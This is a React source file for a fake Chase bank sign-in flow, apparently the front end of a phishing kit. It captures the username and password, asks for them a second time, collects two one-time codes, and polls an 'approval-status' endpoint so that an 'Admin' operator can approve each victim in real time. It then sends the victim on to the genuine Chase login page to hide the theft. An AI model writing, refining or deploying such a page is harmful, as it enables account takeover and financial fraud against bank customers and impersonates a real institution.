'use client';

import React, { useState, useEffect } from 'react';

export default function ChaseFlow() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  
  // Form states
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberUser, setRememberUser] = useState(false);
  const [useToken, setUseToken] = useState(false);
  
  // Step 2 Re-verification states
  const [confirmUsername, setConfirmUsername] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');

  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');

  // Step 1: Login Submission
  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');

    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password, rememberUser, useToken, ip: '127.0.0.1' }),
      });
      const data = await res.json();
      if (data.success) {
        setSessionId(data.sessionId);
        setStep(2);
      } else {
        setErrorMsg('Authentication failed. Please check your credentials.');
      }
    } catch {
      setErrorMsg('Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };

  // Step 2: Confirm Username & Password
  const handleConfirmCredentials = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, confirmUsername, confirmPassword }),
      });
      const data = await res.json();
      if (data.success) setStep(3);
    } finally {
      setLoading(false);
    }
  };

  // Step 3: First OTP
  const handleOtp1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp1 }),
      });
      const data = await res.json();
      if (data.success) setStep(4);
    } finally {
      setLoading(false);
    }
  };

  // Step 4: Second OTP & Polling Trigger
  const handleOtp2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp2 }),
      });
      const data = await res.json();
      if (data.success) setStep(5);
    } finally {
      setLoading(false);
    }
  };

  // Polling mechanism to check approval status from Admin
  useEffect(() => {
    if (step !== 5 || !sessionId) return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(`/api/approval-status/${sessionId}`);
        const data = await res.json();
        if (data.status === 'approved') {
          setStep(6); // Move to Congratulation / Success Screen
        } else if (data.status === 'rejected') {
          setErrorMsg('Verification failed by administrator.');
          setStep(1);
        }
      } catch (err) {
        console.error(err);
      }
    }, 3000);

    return () => clearInterval(interval);
  }, [step, sessionId]);

  return (
    <div style={{ 
      backgroundImage: 'url("/images/chase-bg.png")', 
      backgroundSize: 'cover', 
      backgroundPosition: 'center',
      backgroundRepeat: 'no-repeat',
      minHeight: '100vh', 
      display: 'flex', 
      flexDirection: 'column', 
      alignItems: 'center', 
      justifyContent: 'flex-start', 
      fontFamily: 'Helvetica, Arial, sans-serif', 
      padding: '130px 16px 20px 16px' 
    }}>
      
      {/* Main White Form Card */}
      <div style={{ 
        width: '100%', 
        maxWidth: '340px', 
        backgroundColor: '#ffffff', 
        borderRadius: '8px', 
        padding: '38px 20px', 
        boxShadow: '0 8px 24px rgba(0,0,0,0.25)', 
        boxSizing: 'border-box' 
      }}>
        
        {errorMsg && <div style={{ backgroundColor: '#ffebee', color: '#c62828', padding: '8px', borderRadius: '4px', marginBottom: '14px', fontSize: '13px' }}>{errorMsg}</div>}

        {/* STEP 1: LOGIN FORM */}
        {step === 1 && (
          <form onSubmit={handleLogin}>
            <div style={{ marginBottom: '18px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '13px', color: '#666', marginBottom: '4px' }}>Username</label>
              <input 
                type="text" 
                value={username} 
                onChange={(e) => setUsername(e.target.value)} 
                required 
                style={{ width: '100%', padding: '6px 0 4px 0', fontSize: '15px', border: 'none', borderBottom: '2px solid #0060f0', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
            </div>

            <div style={{ marginBottom: '16px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '13px', color: '#666', marginBottom: '4px' }}>Password</label>
              <input 
                type={showPassword ? 'text' : 'password'} 
                value={password} 
                onChange={(e) => setPassword(e.target.value)} 
                required 
                style={{ width: '100%', padding: '6px 45px 4px 0', fontSize: '15px', border: 'none', borderBottom: '1px solid #ccc', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
              <button 
                type="button" 
                onClick={() => setShowPassword(!showPassword)}
                style={{ position: 'absolute', right: '0', bottom: '6px', background: 'none', border: 'none', color: '#0060f0', fontSize: '13px', fontWeight: 'bold', cursor: 'pointer' }}
              >
                {showPassword ? 'Hide' : 'Show'}
              </button>
            </div>

            {/* Checkbox sizing and alignment fix */}
            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '18px', fontSize: '12px', color: '#333' }}>
              <label style={{ display: 'flex', alignItems: 'center', gap: '6px', cursor: 'pointer' }}>
                <input type="checkbox" checked={rememberUser} onChange={(e) => setRememberUser(e.target.checked)} style={{ width: '16px', height: '16px', accentColor: '#0060f0' }} />
                Remember username
              </label>
              <label style={{ display: 'flex', alignItems: 'center', gap: '6px', cursor: 'pointer' }}>
                <input type="checkbox" checked={useToken} onChange={(e) => setUseToken(e.target.checked)} style={{ width: '16px', height: '16px', accentColor: '#0060f0' }} />
                Use token
              </label>
            </div>

            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer', marginBottom: '16px' }}>
              {loading ? 'Signing in...' : 'Sign in'}
            </button>

            <div style={{ display: 'flex', alignItems: 'center', textAlign: 'center', color: '#888', margin: '14px 0', fontSize: '12px' }}>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
              <span style={{ padding: '0 8px' }}>Or</span>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
            </div>

            <button type="button" style={{ width: '100%', backgroundColor: '#f4f6f9', color: '#0060f0', border: '1px solid #ccd6e0', padding: '11px', borderRadius: '3px', fontWeight: 'bold', fontSize: '14px', cursor: 'pointer', marginBottom: '18px' }}>
              Passwordless sign in
            </button>

            {/* Bottom Links with properly proportioned, close-by arrows */}
            <div style={{ display: 'flex', flexDirection: 'column', gap: '10px', fontSize: '13px' }}>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                <span>Forgot username/password?</span> <span style={{ fontWeight: 'bold', fontSize: '15px' }}>&gt;</span>
              </a>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                <span>Not enrolled? Sign up now.</span> <span style={{ fontWeight: 'bold', fontSize: '15px' }}>&gt;</span>
              </a>
            </div>
          </form>
        )}

        {/* STEP 2: CONFIRM CREDENTIALS */}
        {step === 2 && (
          <form onSubmit={handleConfirmCredentials}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Security Confirmation</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '14px' }}>Please re-enter your username and password to proceed.</p>
            
            <div style={{ marginBottom: '14px' }}>
              <input type="text" placeholder="Confirm Username" value={confirmUsername} onChange={(e) => setConfirmUsername(e.target.value)} required style={{ width: '100%', padding: '10px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', fontSize: '14px' }} />
            </div>
            
            <div style={{ marginBottom: '16px' }}>
              <input type="password" placeholder="Confirm Password" value={confirmPassword} onChange={(e) => setConfirmPassword(e.target.value)} required style={{ width: '100%', padding: '10px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', fontSize: '14px' }} />
            </div>
            
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Processing...' : 'Continue'}
            </button>
          </form>
        )}

        {/* STEP 3: OTP 1 */}
        {step === 3 && (
          <form onSubmit={handleOtp1}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Enter Verification Code</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '14px' }}>We sent a one-time code to your mobile device.</p>
            <div style={{ marginBottom: '16px' }}>
              <input type="text" placeholder="6-digit code" value={otp1} onChange={(e) => setOtp1(e.target.value)} required style={{ width: '100%', padding: '10px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '16px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Verifying...' : 'Verify'}
            </button>
          </form>
        )}

        {/* STEP 4: OTP 2 */}
        {step === 4 && (
          <form onSubmit={handleOtp2}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Additional Authentication</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '14px' }}>Please provide the secondary authorization code.</p>
            <div style={{ marginBottom: '16px' }}>
              <input type="text" placeholder="Secondary code" value={otp2} onChange={(e) => setOtp2(e.target.value)} required style={{ width: '100%', padding: '10px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '16px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Submitting...' : 'Complete Verification'}
            </button>
          </form>
        )}

        {/* STEP 5: WAITING SCREEN */}
        {step === 5 && (
          <div style={{ textAlign: 'center', padding: '18px 0' }}>
            <h3 style={{ color: '#333', marginBottom: '10px', fontSize: '16px' }}>Verifying your details</h3>
            <p style={{ color: '#666', fontSize: '13px', marginBottom: '18px' }}>Please wait while we secure your session. Do not close this window.</p>
            <div style={{ width: '34px', height: '34px', border: '4px solid #f3f3f3', borderTop: '4px solid #0060f0', borderRadius: '50%', animation: 'spin 1s linear infinite', margin: '0 auto' }}></div>
          </div>
        )}

        {/* STEP 6: CONGRATULATIONS / SUCCESS SCREEN */}
        {step === 6 && (
          <div style={{ textAlign: 'center', padding: '10px 0' }}>
            <div style={{ width: '48px', height: '48px', backgroundColor: '#e8f5e9', color: '#2e7d32', borderRadius: '50%', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '24px', margin: '0 auto 16px auto', fontWeight: 'bold' }}>
              ✓
            </div>
            <h3 style={{ color: '#2e7d32', marginBottom: '10px', fontSize: '18px' }}>Congratulations!</h3>
            <p style={{ color: '#555', fontSize: '13px', lineHeight: '1.5', marginBottom: '20px' }}>
              Your account has been successfully verified and approved. You don't need to take any action.
            </p>
            <button 
              onClick={() => window.location.href = 'https://secure.chase.com/web/auth/#/logon/logon/chaseOnline'}
              style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '12px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}
            >
              Continue to Chase Online
            </button>
          </div>
        )}

      </div>

    </div>
  );
}
